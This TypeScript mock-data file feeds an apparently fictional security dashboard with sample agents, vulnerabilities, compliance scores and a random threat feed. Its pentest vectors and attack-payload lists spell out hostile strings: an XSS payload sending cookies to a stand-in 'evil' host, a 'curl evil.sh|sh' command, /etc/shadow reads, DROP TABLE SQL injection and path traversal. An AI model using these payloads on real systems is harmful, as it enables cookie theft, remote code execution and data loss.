import type {
  SecurityAgent,
  AuditLog,
  Tenant,
  TeamMember,
  ComplianceFramework,
  Dependency,
  SdkFeature,
  Vulnerability,
  GeoNode,
  ThreatEvent,
  PentestVector,
} from "./types";

// ---------- Security Agents ----------
export const AGENTS: SecurityAgent[] = [
  {
    id: "threat-hunter",
    name: "Aegis",
    role: "Threat Hunter",
    status: "active",
    lastAction: "Correlated 3 anomalous requests from AS14061 → flagged for auto-block",
    tasksToday: 47,
    threatsMitigated: 12,
    avatar: "from-cyan-400 to-blue-500",
    icon: "Crosshair",
    description:
      "Continuously hunts for indicators of compromise, correlates telemetry across logs, and predicts attack chains before they fire.",
  },
  {
    id: "patch-generator",
    name: "Forge",
    role: "Patch Generator",
    status: "investigating",
    lastAction: "Drafted patch for CVE-2024-31819 in payments-service (PR #4821)",
    tasksToday: 19,
    threatsMitigated: 8,
    avatar: "from-fuchsia-400 to-purple-500",
    icon: "Wrench",
    description:
      "Reads vulnerable code, understands intent, and opens pull requests with verified, test-covered fixes — no copy-paste band-aids.",
  },
  {
    id: "dependency-monitor",
    name: "Sonar",
    role: "Dependency Monitor",
    status: "active",
    lastAction: "Found 4 transitive deps pulling in lodash@4.17.20 — auto-upgrading",
    tasksToday: 33,
    threatsMitigated: 4,
    avatar: "from-emerald-400 to-teal-500",
    icon: "Package",
    description:
      "Watches your dependency graph 24/7, evaluates advisories against your actual usage, and opens upgrade PRs the moment a real risk appears.",
  },
  {
    id: "compliance-auditor",
    name: "Veritas",
    role: "Compliance Auditor",
    status: "idle",
    lastAction: "SOC 2 evidence collection complete — 312/320 controls satisfied",
    tasksToday: 8,
    threatsMitigated: 0,
    avatar: "from-amber-400 to-orange-500",
    icon: "ShieldCheck",
    description:
      "Maps your configuration and code to SOC 2, ISO 27001, HIPAA and GDPR controls, collecting evidence continuously so audits are a non-event.",
  },
  {
    id: "incident-response",
    name: "Sentinel",
    role: "Incident Response",
    status: "active",
    lastAction: "Isolated host prod-web-07, rotated compromised IAM keys, paged on-call",
    tasksToday: 5,
    threatsMitigated: 3,
    avatar: "from-red-400 to-rose-500",
    icon: "Siren",
    description:
      "When an incident is confirmed, takes containment in seconds: isolate hosts, revoke credentials, page humans, and write the postmortem draft.",
  },
];

// ---------- SDK Features ----------
export const SDK_FEATURES: SdkFeature[] = [
  { id: "csp", name: "Content-Security Policy", description: "Strict, nonce-based CSP with report-only rollout.", enabled: true, category: "headers", icon: "FileLock2" },
  { id: "hsts", name: "HSTS", description: "Force HTTPS with preload & subdomains.", enabled: true, category: "headers", icon: "Lock" },
  { id: "csrf", name: "CSRF Protection", description: "Double-submit + signed token cookies.", enabled: true, category: "auth", icon: "KeyRound" },
  { id: "xss", name: "XSS Filtering", description: "Context-aware output sanitization.", enabled: true, category: "injection", icon: "ShieldAlert" },
  { id: "sqli", name: "SQL Injection Detection", description: "AST-aware query inspection & parameterization.", enabled: true, category: "injection", icon: "Database" },
  { id: "ratelimit", name: "Rate Limiting", description: "Token bucket per IP / user / route.", enabled: true, category: "rate-limit", icon: "Gauge" },
  { id: "bot", name: "Bot Protection", description: "Fingerprint + behavior heuristic blocking.", enabled: true, category: "bot", icon: "Bot" },
  { id: "session", name: "Session Security", description: "Rotating IDs, absolute + idle timeout.", enabled: true, category: "session", icon: "Clock" },
  { id: "cookies", name: "Cookie Security", description: "Secure, HttpOnly, SameSite=strict by default.", enabled: true, category: "session", icon: "Cookie" },
  { id: "sanitization", name: "Input Sanitization", description: "Schema-validated, type-coerced inputs.", enabled: true, category: "injection", icon: "Filter" },
  { id: "auth-hardening", name: "Auth Hardening", description: "MFA enforcement, credential stuffing defense.", enabled: false, category: "auth", icon: "Fingerprint" },
  { id: "headers-extra", name: "Security Headers", description: "X-Frame, Referrer-Policy, Permissions-Policy.", enabled: true, category: "headers", icon: "Heading" },
];

// ---------- Vulnerabilities ----------
export const VULNERABILITIES: Vulnerability[] = [
  { id: "v-1", title: "Unparameterized SQL query in search route", category: "sqli", severity: "critical", cvss: 9.8, status: "patching", file: "src/app/api/search/route.ts", line: 42, cwe: "CWE-89", detectedAt: "2025-06-30T11:22:00Z", projectId: "core-api" },
  { id: "v-2", title: "Reflected XSS in redirect parameter", category: "xss", severity: "high", cvss: 7.4, status: "open", file: "src/app/login/page.tsx", line: 88, cwe: "CWE-79", detectedAt: "2025-06-30T09:10:00Z", projectId: "core-api" },
  { id: "v-3", title: "SSRF via image proxy webhook", category: "ssrf", severity: "high", cvss: 8.2, status: "open", file: "src/services/media.ts", line: 121, cwe: "CWE-918", detectedAt: "2025-06-29T18:44:00Z", projectId: "media-svc" },
  { id: "v-4", title: "Missing CSRF token on profile update", category: "csrf", severity: "medium", cvss: 5.4, status: "resolved", file: "src/app/settings/page.tsx", line: 30, cwe: "CWE-352", detectedAt: "2025-06-28T08:02:00Z", projectId: "core-api" },
  { id: "v-5", title: "Path traversal in file download", category: "rce", severity: "critical", cvss: 9.1, status: "open", file: "src/app/api/download/route.ts", line: 17, cwe: "CWE-22", detectedAt: "2025-06-30T03:55:00Z", projectId: "core-api" },
  { id: "v-6", title: "Hardcoded AWS access key", category: "secret-leak", severity: "critical", cvss: 9.0, status: "patching", file: ".env.example", line: 4, cwe: "CWE-798", detectedAt: "2025-06-30T07:40:00Z", projectId: "core-api" },
  { id: "v-7", title: "Insecure dependency: lodash@4.17.20", category: "insecure-dep", severity: "high", cvss: 7.2, status: "open", file: "package.json", line: 0, cwe: "CWE-1104", detectedAt: "2025-06-27T14:11:00Z", projectId: "core-api" },
  { id: "v-8", title: "Weak TLS cipher suite on legacy endpoint", category: "misconfig", severity: "medium", cvss: 5.9, status: "open", file: "nginx/legacy.conf", line: 12, cwe: "CWE-326", detectedAt: "2025-06-26T22:30:00Z", projectId: "edge" },
  { id: "v-9", title: "Session fixation on password reset", category: "auth", severity: "medium", cvss: 6.5, status: "resolved", file: "src/app/auth/reset/route.ts", line: 64, cwe: "CWE-384", detectedAt: "2025-06-25T10:00:00Z", projectId: "core-api" },
  { id: "v-10", title: "MD5 used for password hashing", category: "crypto", severity: "high", cvss: 7.5, status: "accepted", file: "src/lib/legacy-hash.ts", line: 8, cwe: "CWE-327", detectedAt: "2025-06-24T16:20:00Z", projectId: "legacy" },
];

// ---------- Dependencies ----------
export const DEPENDENCIES: Dependency[] = [
  { name: "next", version: "16.1.1", latest: "16.1.1", vulns: 0, severity: "info", license: "MIT", outdated: false },
  { name: "lodash", version: "4.17.20", latest: "4.17.21", vulns: 2, severity: "high", license: "MIT", outdated: true },
  { name: "axios", version: "1.6.0", latest: "1.7.9", vulns: 1, severity: "medium", license: "MIT", outdated: true },
  { name: "jsonwebtoken", version: "9.0.0", latest: "9.0.2", vulns: 1, severity: "high", license: "MIT", outdated: true },
  { name: "express", version: "4.18.2", latest: "4.21.2", vulns: 0, severity: "info", license: "MIT", outdated: true },
  { name: "ws", version: "8.11.0", latest: "8.18.0", vulns: 1, severity: "medium", license: "MIT", outdated: true },
  { name: "prisma", version: "6.11.1", latest: "6.11.1", vulns: 0, severity: "info", license: "Apache-2.0", outdated: false },
  { name: "handlebars", version: "4.7.7", latest: "4.7.8", vulns: 1, severity: "high", license: "MIT", outdated: true },
];

// ---------- Compliance ----------
export const COMPLIANCE: ComplianceFramework[] = [
  { id: "soc2", name: "SOC 2 Type II", short: "SOC2", controls: 320, passed: 312, status: "warning", nextAudit: "2025-09-14" },
  { id: "iso27001", name: "ISO 27001:2022", short: "ISO", controls: 114, passed: 109, status: "compliant", nextAudit: "2025-11-02" },
  { id: "hipaa", name: "HIPAA Security Rule", short: "HIPAA", controls: 54, passed: 54, status: "compliant", nextAudit: "2026-01-20" },
  { id: "gdpr", name: "GDPR", short: "GDPR", controls: 99, passed: 88, status: "warning", nextAudit: "2025-10-30" },
  { id: "pci", name: "PCI DSS v4.0", short: "PCI", controls: 78, passed: 61, status: "non-compliant", nextAudit: "2025-08-05" },
];

// ---------- Tenants ----------
export const TENANTS: Tenant[] = [
  { id: "t-1", name: "Acme Corp", plan: "enterprise", seats: 50, usedSeats: 38, projects: 12, score: 94, region: "us-east-1" },
  { id: "t-2", name: "Globex", plan: "business", seats: 20, usedSeats: 17, projects: 6, score: 88, region: "eu-west-1" },
  { id: "t-3", name: "Initech", plan: "team", seats: 10, usedSeats: 9, projects: 3, score: 76, region: "ap-south-1" },
  { id: "t-4", name: "Umbrella", plan: "enterprise", seats: 100, usedSeats: 72, projects: 24, score: 91, region: "us-west-2" },
  { id: "t-5", name: "Stark Industries", plan: "business", seats: 25, usedSeats: 12, projects: 5, score: 83, region: "us-east-1" },
];

// ---------- Team ----------
export const TEAM: TeamMember[] = [
  { id: "u-1", name: "Dana Scully", email: "dana@acme.io", role: "owner", status: "active", lastActive: "2m ago", mfa: true },
  { id: "u-2", name: "Fox Mulder", email: "fox@acme.io", role: "admin", status: "active", lastActive: "14m ago", mfa: true },
  { id: "u-3", name: "Walter Skinner", email: "walter@acme.io", role: "analyst", status: "active", lastActive: "1h ago", mfa: true },
  { id: "u-4", name: "John Doggett", email: "john@acme.io", role: "developer", status: "active", lastActive: "3h ago", mfa: false },
  { id: "u-5", name: "Monica Reyes", email: "monica@acme.io", role: "developer", status: "invited", lastActive: "—", mfa: false },
  { id: "u-6", name: "Cigarette Man", email: "cm@acme.io", role: "viewer", status: "suspended", lastActive: "5d ago", mfa: true },
];

// ---------- Audit logs ----------
const auditActions = [
  ["dana@acme.io", "logged in", "console.acme.io", "success"],
  ["Aegis (agent)", "blocked IP 185.220.101.42", "edge-firewall", "success"],
  ["fox@acme.io", "rotated secret AWS_KEY", "secrets-vault", "success"],
  ["Veritas (agent)", "collected SOC2 evidence", "compliance/soc2", "success"],
  ["john@acme.io", "attempted delete project", "projects/core-api", "denied"],
  ["Sentinel (agent)", "isolated host prod-web-07", "infra/hosts", "success"],
  ["unknown", "failed MFA x5", "auth/2fa", "denied"],
  ["Forge (agent)", "opened PR #4821", "repo/payments-service", "success"],
  ["walter@acme.io", "exported threat report", "reports/threats-2025-06", "success"],
  ["Sonar (agent)", "upgraded lodash", "repo/core-api", "success"],
] as const;

export const AUDIT_LOGS: AuditLog[] = auditActions.map((a, i) => ({
  id: `a-${i}`,
  actor: a[0],
  action: a[1],
  resource: a[2],
  ip: `10.0.${Math.floor(i / 4)}.${i * 17 % 250 + 2}`,
  timestamp: Date.now() - i * 1000 * 60 * (3 + (i % 5)),
  result: a[3] as AuditLog["result"],
}));

// ---------- Geo threat nodes ----------
export const GEO_NODES: GeoNode[] = [
  { city: "Beijing", countryCode: "CN", lat: 39.9042, lng: 116.4074, attacks: 18420, topType: "scanning" },
  { city: "Moscow", countryCode: "RU", lat: 55.7558, lng: 37.6173, attacks: 14210, topType: "bruteforce" },
  { city: "Kyiv", countryCode: "UA", lat: 50.4501, lng: 30.5234, attacks: 9870, topType: "ddos" },
  { city: "Tehran", countryCode: "IR", lat: 35.6892, lng: 51.389, attacks: 7640, topType: "sqli" },
  { city: "São Paulo", countryCode: "BR", lat: -23.5505, lng: -46.6333, attacks: 6120, topType: "bot" },
  { city: "Lagos", countryCode: "NG", lat: 6.5244, lng: 3.3792, attacks: 4980, topType: "bruteforce" },
  { city: "Mumbai", countryCode: "IN", lat: 19.076, lng: 72.8777, attacks: 4310, topType: "xss" },
  { city: "Jakarta", countryCode: "ID", lat: -6.2088, lng: 106.8456, attacks: 3870, topType: "path-traversal" },
  { city: "Hanoi", countryCode: "VN", lat: 21.0285, lng: 105.8542, attacks: 3290, topType: "rce" },
  { city: "Sofia", countryCode: "BG", lat: 42.6977, lng: 23.3219, attacks: 2740, topType: "csrf" },
];

// ---------- Pentest vectors ----------
export const PENTEST_VECTORS: PentestVector[] = [
  { id: "pt-1", name: "Reflected XSS", category: "xss", status: "fail", detail: "Search input reflects unsanitized payload.", payload: `"><script>fetch('//evil/?c='+document.cookie)</script>` },
  { id: "pt-2", name: "SQL Injection", category: "sqli", status: "fail", detail: "Boolean-based blind SQLi in /api/user.", payload: `' OR 1=1-- -` },
  { id: "pt-3", name: "CSRF on Settings", category: "csrf", status: "blocked", detail: "SentinelOS CSRF middleware blocked the forged request.", payload: "POST /settings with cross-origin token" },
  { id: "pt-4", name: "Path Traversal", category: "path-traversal", status: "fail", detail: "Download endpoint leaks /etc/passwd.", payload: `../../../etc/passwd` },
  { id: "pt-5", name: "Brute Force Login", category: "bruteforce", status: "blocked", detail: "Rate limiter throttled 10k attempts/min.", payload: "rockyou.txt subset" },
  { id: "pt-6", name: "API Abuse", category: "api-abuse", status: "pass", detail: "No IDOR found in /api/orders/:id.", payload: "Sequential ID enumeration" },
  { id: "pt-7", name: "Stored XSS", category: "xss", status: "pass", detail: "Comments are sanitized server-side.", payload: `<img src=x onerror=alert(1)>` },
  { id: "pt-8", name: "Auth Bypass", category: "bruteforce", status: "blocked", detail: "MFA enforced; credential stuffing detected.", payload: "JWT alg=none attempt" },
];

// threat type labels
export const THREAT_TYPE_LABEL: Record<ThreatEvent["type"], string> = {
  sqli: "SQL Injection",
  xss: "Cross-Site Scripting",
  bruteforce: "Brute Force",
  ddos: "DDoS",
  "path-traversal": "Path Traversal",
  bot: "Bot Traffic",
  csrf: "CSRF",
  rce: "Remote Code Exec",
  scanning: "Port Scanning",
};

export const SEVERITY_META: Record<string, { color: string; label: string }> = {
  critical: { color: "accent-red", label: "Critical" },
  high: { color: "accent-amber", label: "High" },
  medium: { color: "accent-amber", label: "Medium" },
  low: { color: "accent-cyan", label: "Low" },
  info: { color: "accent-violet", label: "Info" },
};

// Generate a realistic-looking threat feed entry
const ATTACK_PAYLOADS: Record<ThreatEvent["type"], string[]> = {
  sqli: ["' OR '1'='1' --", "1; DROP TABLE users--", " UNION SELECT NULL, version()--"],
  xss: [`"><script>alert(1)</script>`, "<img src=x onerror=alert(1)>", "javascript:alert(document.cookie)"],
  bruteforce: ["admin:admin", "root:toor", "POST /login × 9400"],
  ddos: ["SYN flood 2.3Mpps", "UDP amplification 41Gbps", "HTTP/2 rapid reset"],
  "path-traversal": ["../../etc/passwd", "..\\..\\windows\\win.ini", "%2e%2e%2f%2e%2e%2fetc%2fshadow"],
  bot: ["headless chrome /24 scan", "scrapy user-agent crawl", "datacenter AS scraping"],
  csrf: ["forged POST /transfer", "cross-origin /settings/email", "img-based GET /admin/delete"],
  rce: ["$(curl evil.sh|sh)", "; cat /etc/shadow", "system('id')"],
  scanning: ["nmap -sV full sweep", "masscan 0.0.0.0/0:443", "directory bruteforce gobuster"],
};

const COUNTRIES = GEO_NODES.map((n) => ({ name: n.city, countryCode: n.countryCode, lat: n.lat, lng: n.lng }));

let threatCounter = 0;
export function makeThreat(overrides: Partial<ThreatEvent> = {}): ThreatEvent {
  const types = Object.keys(ATTACK_PAYLOADS) as ThreatEvent["type"][];
  const type = types[Math.floor(Math.random() * types.length)];
  const src = COUNTRIES[Math.floor(Math.random() * COUNTRIES.length)];
  const severities: ThreatEvent["severity"][] = ["critical", "high", "high", "medium", "medium", "low", "low", "info"];
  const targets = ["/api/login", "/api/search", "/api/users", "/admin", "/api/download", "/graphql", "/api/orders", "/wp-login.php"];
  threatCounter++;
  return {
    id: `th-${Date.now()}-${threatCounter}`,
    type,
    sourceIp: `${Math.floor(Math.random() * 223 + 1)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}`,
    sourceCountry: src.name,
    countryCode: src.countryCode,
    target: targets[Math.floor(Math.random() * targets.length)],
    severity: severities[Math.floor(Math.random() * severities.length)],
    blocked: Math.random() > 0.18,
    timestamp: Date.now(),
    payload: ATTACK_PAYLOADS[type][Math.floor(Math.random() * ATTACK_PAYLOADS[type].length)],
    lat: src.lat,
    lng: src.lng,
    ...overrides,
  };
}

export function seedThreats(n: number): ThreatEvent[] {
  const out: ThreatEvent[] = [];
  for (let i = 0; i < n; i++) {
    out.push(makeThreat({ timestamp: Date.now() - i * (4000 + Math.random() * 8000) }));
  }
  return out;
}
